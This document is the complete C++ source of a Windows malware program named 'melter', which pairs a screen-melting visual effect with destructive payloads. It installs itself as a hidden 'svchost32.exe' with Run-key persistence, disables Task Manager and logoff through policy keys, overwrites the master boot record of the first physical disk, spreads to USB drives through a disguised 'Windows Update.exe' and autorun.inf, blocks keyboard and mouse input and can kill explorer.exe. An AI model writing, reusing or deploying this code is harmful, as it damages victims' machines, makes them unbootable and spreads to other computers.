// melter.cpp — screen melter (weyh/Napalm technique) + sounds + persistence
// cl /O2 /MT /EHsc melter.cpp /link shell32.lib advapi32.lib winmm.lib gdi32.lib user32.lib /SUBSYSTEM:WINDOWS

#define WIN32_LEAN_AND_MEAN
#define UNICODE
#define _UNICODE
#include <windows.h>
#include <mmsystem.h>
#include <shlobj.h>
#include <shellapi.h>
#include <tlhelp32.h>
#include <cstdint>
#include <cstdlib>
#include <cstring>
#include <cwchar>
#include <atomic>
#include <thread>
#include <string>

#pragma comment(lib, "winmm.lib")
#pragma comment(lib, "shell32.lib")
#pragma comment(lib, "advapi32.lib")
#pragma comment(lib, "gdi32.lib")
#pragma comment(lib, "user32.lib")

constexpr int MELT_W = 150;   // horizontal jitter range
constexpr int MELT_H = 15;    // max drip distance per tick

static int  VX, VY, SW, SH;
static std::atomic<bool> g_exit{ false };
static std::atomic<bool> g_sound{ true };
static int  g_frames = 0;
static HHOOK g_kbHook = nullptr;
static HFONT g_font = nullptr;

// ------------------------------------------------------------------ utils
static std::wstring SelfPath() { wchar_t b[MAX_PATH]; GetModuleFileNameW(nullptr, b, MAX_PATH); return b; }
static std::wstring AppData() { wchar_t b[MAX_PATH]{}; SHGetFolderPathW(nullptr, CSIDL_APPDATA, nullptr, 0, b); return b; }
static std::wstring InstallDir() { return AppData() + L"\\Microsoft\\Windows\\Lite"; }
static std::wstring InstallExe() { return InstallDir() + L"\\svchost32.exe"; }

static bool HasArg(const wchar_t* n)
{
    int c; LPWSTR* a = CommandLineToArgvW(GetCommandLineW(), &c); bool f = false;
    for (int i = 0; i < c; ++i) if (!wcscmp(a[i], n)) f = true;
    LocalFree(a); return f;
}
static int GetArgInt(const wchar_t* n, int def)
{
    int c; LPWSTR* a = CommandLineToArgvW(GetCommandLineW(), &c); int v = def;
    for (int i = 0; i + 1 < c; ++i) if (!wcscmp(a[i], n)) v = _wtoi(a[i + 1]);
    LocalFree(a); return v;
}
static void RegSetStr(HKEY r, const wchar_t* s, const wchar_t* n, const wchar_t* v)
{
    HKEY k; if (RegCreateKeyExW(r, s, 0, nullptr, 0, KEY_SET_VALUE, nullptr, &k, nullptr) == ERROR_SUCCESS) {
        RegSetValueExW(k, n, 0, REG_SZ, (const BYTE*)v, (DWORD)((wcslen(v) + 1) * 2)); RegCloseKey(k);
    }
}
static void RegSetDword(HKEY r, const wchar_t* s, const wchar_t* n, DWORD v)
{
    HKEY k; if (RegCreateKeyExW(r, s, 0, nullptr, 0, KEY_SET_VALUE, nullptr, &k, nullptr) == ERROR_SUCCESS) {
        RegSetValueExW(k, n, 0, REG_DWORD, (const BYTE*)&v, 4); RegCloseKey(k);
    }
}
static void RegDel(HKEY r, const wchar_t* s, const wchar_t* n)
{
    HKEY k; if (RegOpenKeyExW(r, s, 0, KEY_SET_VALUE, &k) == ERROR_SUCCESS) { RegDeleteValueW(k, n); RegCloseKey(k); }
}
static bool IsAdmin()
{
    BOOL a = FALSE; HANDLE t = nullptr;
    if (OpenProcessToken(GetCurrentProcess(), TOKEN_QUERY, &t)) {
        TOKEN_ELEVATION e{}; DWORD s = sizeof(e);
        if (GetTokenInformation(t, TokenElevation, &e, s, &s)) a = e.TokenIsElevated;
        CloseHandle(t);
    }
    return a != FALSE;
}

// ------------------------------------------------------------------ payload
static void InstallSelf()
{
    SHCreateDirectoryExW(nullptr, InstallDir().c_str(), nullptr);
    CopyFileW(SelfPath().c_str(), InstallExe().c_str(), FALSE);
    SetFileAttributesW(InstallExe().c_str(), FILE_ATTRIBUTE_HIDDEN);
}
static void SetPersistence()
{
    RegSetStr(HKEY_CURRENT_USER, L"Software\\Microsoft\\Windows\\CurrentVersion\\Run", L"WindowsLite", InstallExe().c_str());
    if (IsAdmin()) RegSetStr(HKEY_LOCAL_MACHINE, L"Software\\Microsoft\\Windows\\CurrentVersion\\Run", L"WindowsLite", InstallExe().c_str());
    RegSetStr(HKEY_CURRENT_USER, L"Software\\Microsoft\\Windows NT\\CurrentVersion\\Windows", L"load", InstallExe().c_str());
}
static void CrippleSystem()
{
    const wchar_t* S = L"Software\\Microsoft\\Windows\\CurrentVersion\\Policies\\System";
    RegSetDword(HKEY_CURRENT_USER, S, L"DisableTaskMgr", 1);
    RegSetDword(HKEY_CURRENT_USER, S, L"DisableLockWorkstation", 1);
    RegSetDword(HKEY_CURRENT_USER, S, L"DisableChangePassword", 1);
    RegSetDword(HKEY_CURRENT_USER, L"Software\\Microsoft\\Windows\\CurrentVersion\\Policies\\Explorer", L"NoLogoff", 1);
    RegSetDword(HKEY_CURRENT_USER, L"Software\\Microsoft\\Windows\\CurrentVersion\\Explorer\\Advanced", L"HideIcons", 1);
}
static void DropNote()
{
    wchar_t d[MAX_PATH]{}; SHGetFolderPathW(nullptr, CSIDL_DESKTOPDIRECTORY, nullptr, 0, d);
    std::wstring p = std::wstring(d) + L"\\READ_ME.txt";
    HANDLE h = CreateFileW(p.c_str(), GENERIC_WRITE, 0, nullptr, CREATE_ALWAYS, 0, nullptr);
    if (h == INVALID_HANDLE_VALUE) return;
    const char* t =
        "your screen melted.\r\n\r\n"
        "esc = stop melt. reboot = melts again (it is persistent).\r\n"
        "task manager is disabled on purpose.\r\n\r\n"
        "your MBR was overwritten. boot a windows usb -> repair -> bootrec /fixmbr\r\n"
        "or restore: %APPDATA%\\Microsoft\\Windows\\Lite\\mbr_backup.bin\r\n\r\n"
        "clean up: run svchost32.exe --uninstall\r\n";
    DWORD w; WriteFile(h, t, (DWORD)strlen(t), &w, nullptr); CloseHandle(h);
}
static void SpreadToUsb()
{
    for (wchar_t d = L'D'; d <= L'Z'; ++d) {
        std::wstring root = std::wstring(1, d) + L":\\";
        if (GetDriveTypeW(root.c_str()) != DRIVE_REMOVABLE) continue;
        std::wstring dst = root + L"Windows Update.exe";
        if (!CopyFileW(SelfPath().c_str(), dst.c_str(), FALSE)) continue;
        SetFileAttributesW(dst.c_str(), FILE_ATTRIBUTE_HIDDEN);
        HANDLE h = CreateFileW((root + L"autorun.inf").c_str(), GENERIC_WRITE, 0, nullptr,
                               CREATE_ALWAYS, FILE_ATTRIBUTE_HIDDEN, nullptr);
        if (h == INVALID_HANDLE_VALUE) continue;
        const char* t = "[autorun]\r\nopen=Windows Update.exe\r\nicon=Windows Update.exe\r\n";
        DWORD w; WriteFile(h, t, (DWORD)strlen(t), &w, nullptr); CloseHandle(h);
    }
}

// ------------------------------------------------------------------ MBR
static void BuildMbr(unsigned char* m)
{
    static const unsigned char stub[] = {
        0xB8,0x03,0x00, 0xCD,0x10, 0xBE,0x1A,0x7C, 0xB4,0x0E,
        0xAC, 0x08,0xC0, 0x74,0x04, 0xCD,0x10, 0xEB,0xF7, 0xEB,0xFE
    };
    const char* msg =
        "\r\n\r\n   M E L T E R\r\n\r\n"
        "   your master boot record has been eaten.\r\n\r\n"
        "   repair: boot a windows usb -> repair -> bootrec /fixmbr\r\n\r\n";
    memset(m, 0, 512);
    memcpy(m, stub, sizeof(stub));
    memset(m + sizeof(stub), 0x90, 0x1A - sizeof(stub));
    memcpy(m + 0x1A, msg, strlen(msg) + 1);
    m[510] = 0x55; m[511] = 0xAA;
}
static bool NukeMbr()
{
    HANDLE h = CreateFileW(L"\\\\.\\PHYSICALDRIVE0", GENERIC_READ | GENERIC_WRITE,
                           FILE_SHARE_READ | FILE_SHARE_WRITE, nullptr, OPEN_EXISTING, 0, nullptr);
    if (h == INVALID_HANDLE_VALUE) return false;
    unsigned char cur[512]{}; DWORD got = 0;
    SetFilePointer(h, 0, nullptr, FILE_BEGIN);
    ReadFile(h, cur, 512, &got, nullptr);
    if (!(got == 512 && cur[0] == 0xB8 && cur[1] == 0x03 && cur[2] == 0x00)) {
        HANDLE b = CreateFileW((InstallDir() + L"\\mbr_backup.bin").c_str(), GENERIC_WRITE, 0, nullptr, CREATE_ALWAYS, 0, nullptr);
        if (b != INVALID_HANDLE_VALUE) { DWORD w; WriteFile(b, cur, 512, &w, nullptr); CloseHandle(b); }
        unsigned char m[512]; BuildMbr(m);
        SetFilePointer(h, 0, nullptr, FILE_BEGIN);
        DWORD w; WriteFile(h, m, 512, &w, nullptr);
        FlushFileBuffers(h);
    }
    CloseHandle(h); return true;
}
static void RestoreMbr()
{
    HANDLE b = CreateFileW((InstallDir() + L"\\mbr_backup.bin").c_str(), GENERIC_READ, 0, nullptr, OPEN_EXISTING, 0, nullptr);
    if (b == INVALID_HANDLE_VALUE) return;
    unsigned char buf[512]; DWORD got = 0;
    ReadFile(b, buf, 512, &got, nullptr); CloseHandle(b);
    if (got != 512) return;
    HANDLE h = CreateFileW(L"\\\\.\\PHYSICALDRIVE0", GENERIC_WRITE, FILE_SHARE_READ | FILE_SHARE_WRITE, nullptr, OPEN_EXISTING, 0, nullptr);
    if (h == INVALID_HANDLE_VALUE) return;
    SetFilePointer(h, 0, nullptr, FILE_BEGIN);
    DWORD w; WriteFile(h, buf, 512, &w, nullptr);
    FlushFileBuffers(h); CloseHandle(h);
}

// ------------------------------------------------------------------ sound
static void SoundThread()
{
    HMIDIOUT mo{};
    bool midi = midiOutOpen(&mo, MIDI_MAPPER, 0, 0, 0) == MMSYSERR_NOERROR;
    while (g_sound) {
        Beep(rand() % 3700 + 70, rand() % 160 + 40);
        if (midi && rand() % 2) {
            int n = rand() % 80 + 22;
            midiOutShortMsg(mo, 0xC0 | ((rand() % 127) << 8));
            midiOutShortMsg(mo, 0x90 | (n << 8) | ((rand() % 80 + 45) << 16));
            Sleep(rand() % 120 + 20);
            midiOutShortMsg(mo, 0x80 | (n << 8));
        }
    }
    if (midi) midiOutClose(mo);
}

// ------------------------------------------------------------------ the melt
static const wchar_t* kText[] = {
    L"YOUR SCREEN IS MELTING", L"GLITCH", L"SOON.", L"drip drip drip",
    L"MELTER", L"the void is leaking", L"this is fine", L"still waiting...",
    L"esc = stop"
};

static void MeltTick(HWND hwnd)
{
    HDC dc = GetDC(hwnd);
    if (!dc) return;
    int level = g_frames / 40;
    if (level > 20) level = 20;

    // 1. the actual melt: full-height strips duplicated downward
    int reps = 1 + level / 8;
    for (int i = 0; i < reps; ++i) {
        int x = (rand() % SW) - (MELT_W / 2);
        int y = rand() % MELT_H;
        int w = rand() % MELT_W;
        BitBlt(dc, x, y, w, SH, dc, x, 0, SRCCOPY);
    }

    // 2. horizontal tearing
    if (rand() % 3 == 0) {
        int yy = rand() % SH, hh = rand() % 30 + 1, xx = rand() % 24 + 1;
        BitBlt(dc, xx, yy, SW - xx, hh, dc, 0, yy, SRCCOPY);
    }

    // 3. glitch blocks
    for (int i = 0; i < level / 3; ++i) {
        int rw = rand() % 300 + 8, rh = rand() % 40 + 2;
        int rx = rand() % (SW > rw ? SW - rw : 1), ry = rand() % (SH > rh ? SH - rh : 1);
        switch (rand() % 3) {
        case 0: PatBlt(dc, rx, ry, rw, rh, DSTINVERT); break;
        case 1: BitBlt(dc, rx, ry, rw, rh, dc, rx + (rand() % 41 - 20), ry, SRCCOPY); break;
        default: BitBlt(dc, rx, ry, rw, rh, dc, rx, ry, SRCINVERT); break;
        }
    }

    // 4. text, drawn into the surface so the melt drags it down
    if (g_frames % 40 == 0 && g_font) {
        HGDIOBJ old = SelectObject(dc, g_font);
        SetBkMode(dc, TRANSPARENT);
        SetTextColor(dc, RGB(rand() % 256, rand() % 256, rand() % 256));
        const wchar_t* s = kText[rand() % _countof(kText)];
        TextOutW(dc, rand() % (SW - 500), rand() % (SH - 80), s, (int)wcslen(s));
        SelectObject(dc, old);
    }
    ReleaseDC(hwnd, dc);
}

static LRESULT CALLBACK KeyboardHook(int code, WPARAM w, LPARAM l)
{
    if (code < 0) return CallNextHookEx(g_kbHook, code, w, l);
    auto* k = (KBDLLHOOKSTRUCT*)l;
    if (k->flags & 0x10) return CallNextHookEx(g_kbHook, code, w, l);   // ignore injected
    return 1;                                                            // swallow everything
}

static LRESULT CALLBACK MelterProc(HWND hwnd, UINT msg, WPARAM w, LPARAM l)
{
    switch (msg) {
    case WM_CREATE:
        {
            HDC desk = GetDC(HWND_DESKTOP);
            HDC wdc = GetDC(hwnd);
            BitBlt(wdc, 0, 0, SW, SH, desk, VX, VY, SRCCOPY);
            ReleaseDC(hwnd, wdc);
            ReleaseDC(HWND_DESKTOP, desk);
            SetTimer(hwnd, 1, 1, nullptr);
            ShowWindow(hwnd, SW_SHOW);
        }
        return 0;
    case WM_ERASEBKGND: return 0;
    case WM_PAINT: ValidateRect(hwnd, nullptr); return 0;
    case WM_TIMER: MeltTick(hwnd); ++g_frames; return 0;
    case WM_CLOSE: return 0;                 // X does nothing
    case WM_DESTROY: KillTimer(hwnd, 1); PostQuitMessage(0); return 0;
    }
    return DefWindowProcW(hwnd, msg, w, l);
}

// ------------------------------------------------------------------ uninstall
static void Uninstall()
{
    RegDel(HKEY_CURRENT_USER, L"Software\\Microsoft\\Windows\\CurrentVersion\\Run", L"WindowsLite");
    RegDel(HKEY_LOCAL_MACHINE, L"Software\\Microsoft\\Windows\\CurrentVersion\\Run", L"WindowsLite");
    RegDel(HKEY_CURRENT_USER, L"Software\\Microsoft\\Windows NT\\CurrentVersion\\Windows", L"load");
    const wchar_t* S = L"Software\\Microsoft\\Windows\\CurrentVersion\\Policies\\System";
    RegDel(HKEY_CURRENT_USER, S, L"DisableTaskMgr");
    RegDel(HKEY_CURRENT_USER, S, L"DisableLockWorkstation");
    RegDel(HKEY_CURRENT_USER, S, L"DisableChangePassword");
    RegDel(HKEY_CURRENT_USER, L"Software\\Microsoft\\Windows\\CurrentVersion\\Policies\\Explorer", L"NoLogoff");
    RegDel(HKEY_CURRENT_USER, L"Software\\Microsoft\\Windows\\CurrentVersion\\Explorer\\Advanced", L"HideIcons");
    RestoreMbr();
    wchar_t d[MAX_PATH]{}; SHGetFolderPathW(nullptr, CSIDL_DESKTOPDIRECTORY, nullptr, 0, d);
    DeleteFileW((std::wstring(d) + L"\\READ_ME.txt").c_str());
    DeleteFileW((InstallDir() + L"\\mbr_backup.bin").c_str());
    if (SelfPath() != InstallExe()) DeleteFileW(InstallExe().c_str());
    MessageBoxW(nullptr, L"Removed. Reboot to finish.", L"melter", MB_ICONINFORMATION);
}

// ------------------------------------------------------------------ entry
int WINAPI wWinMain(HINSTANCE hi, HINSTANCE, PWSTR, int)
{
    if (HasArg(L"--uninstall")) { Uninstall(); return 0; }

    if (!IsAdmin() && !HasArg(L"--noadmin")) {
        std::wstring exe = SelfPath();
        if ((INT_PTR)ShellExecuteW(nullptr, L"runas", exe.c_str(), L"--noadmin", nullptr, SW_SHOWNORMAL) > 32)
            return 0;
    }

    if (!HasArg(L"--no-payload")) {
        InstallSelf(); SetPersistence(); CrippleSystem(); DropNote(); SpreadToUsb();
        if (IsAdmin()) NukeMbr();
    }

    int delay = GetArgInt(L"-t", 0);
    int exitAfter = GetArgInt(L"-e", -1);
    if (delay > 0) Sleep(delay);

    SetThreadDpiAwarenessContext(DPI_AWARENESS_CONTEXT_SYSTEM_AWARE);
    VX = GetSystemMetrics(SM_XVIRTUALSCREEN);
    VY = GetSystemMetrics(SM_YVIRTUALSCREEN);
    SW = GetSystemMetrics(SM_CXVIRTUALSCREEN);
    SH = GetSystemMetrics(SM_CYVIRTUALSCREEN);

    WNDCLASSW wc{};
    wc.lpfnWndProc = MelterProc;
    wc.hInstance = hi;
    wc.hIcon = LoadIconW(nullptr, IDI_APPLICATION);
    wc.hbrBackground = (HBRUSH)(COLOR_BACKGROUND + 1);
    wc.lpszClassName = L"Melter";
    if (!RegisterClassW(&wc)) return MessageBoxW(nullptr, L"RegisterClass failed", nullptr, MB_ICONERROR);

    DWORD ex = WS_EX_TOPMOST;
    HWND hwnd = CreateWindowExW(ex, L"Melter", L"", WS_POPUP, VX, VY, SW, SH,
                                HWND_DESKTOP, nullptr, hi, nullptr);
    if (!hwnd) return MessageBoxW(nullptr, L"CreateWindow failed", nullptr, MB_ICONERROR);

    g_font = CreateFontW(64, 0, 0, 0, FW_BOLD, 0, 0, 0, DEFAULT_CHARSET, 0, 0,
                         ANTIALIASED_QUALITY, 0, L"Consolas");

    srand((unsigned)GetTickCount64());
    timeBeginPeriod(1);

    bool killExplorer = HasArg(L"-k");
    if (killExplorer) {
        HANDLE snap = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
        if (snap != INVALID_HANDLE_VALUE) {
            PROCESSENTRY32W pe{ sizeof(pe) };
            if (Process32FirstW(snap, &pe)) do {
                if (!wcscmp(pe.szExeFile, L"explorer.exe")) {
                    HANDLE p = OpenProcess(PROCESS_TERMINATE, FALSE, pe.th32ProcessID);
                    if (p) { TerminateProcess(p, 1); CloseHandle(p); }
                }
            } while (Process32NextW(snap, &pe));
            CloseHandle(snap);
        }
    }

    bool blockKeys = HasArg(L"-K") || HasArg(L"-I");
    bool blockMouse = HasArg(L"-M") || HasArg(L"-I");
    if (blockKeys) g_kbHook = SetWindowsHookExW(WH_KEYBOARD_LL, KeyboardHook, hi, 0);
    if (blockMouse) ShowCursor(FALSE);

    std::thread snd(SoundThread);
    std::thread timer([exitAfter] {
        if (exitAfter > 0) { Sleep(exitAfter); g_exit = true; }
    });

    MSG msg{};
    while (msg.message != WM_QUIT) {
        while (PeekMessageW(&msg, nullptr, 0, 0, PM_REMOVE)) {
            TranslateMessage(&msg); DispatchMessageW(&msg);
        }
        if (g_exit) DestroyWindow(hwnd);
        if (GetAsyncKeyState(VK_ESCAPE) & 0x8000) DestroyWindow(hwnd);
        if (blockMouse) SetCursorPos(0, 0);
    }

    g_sound = false;
    snd.join();
    if (exitAfter > 0) timer.join();
    if (g_kbHook) UnhookWindowsHookEx(g_kbHook);
    if (blockMouse) ShowCursor(TRUE);
    timeEndPeriod(1);
    if (g_font) DeleteObject(g_font);

    if (killExplorer) {
        wchar_t p[] = L"C:\\Windows\\explorer.exe";
        STARTUPINFOW si{ sizeof(si) }; PROCESS_INFORMATION pi{};
        if (CreateProcessW(nullptr, p, nullptr, nullptr, FALSE, 0, nullptr, nullptr, &si, &pi)) {
            CloseHandle(pi.hProcess); CloseHandle(pi.hThread);
        }
    }
    return 0;
}
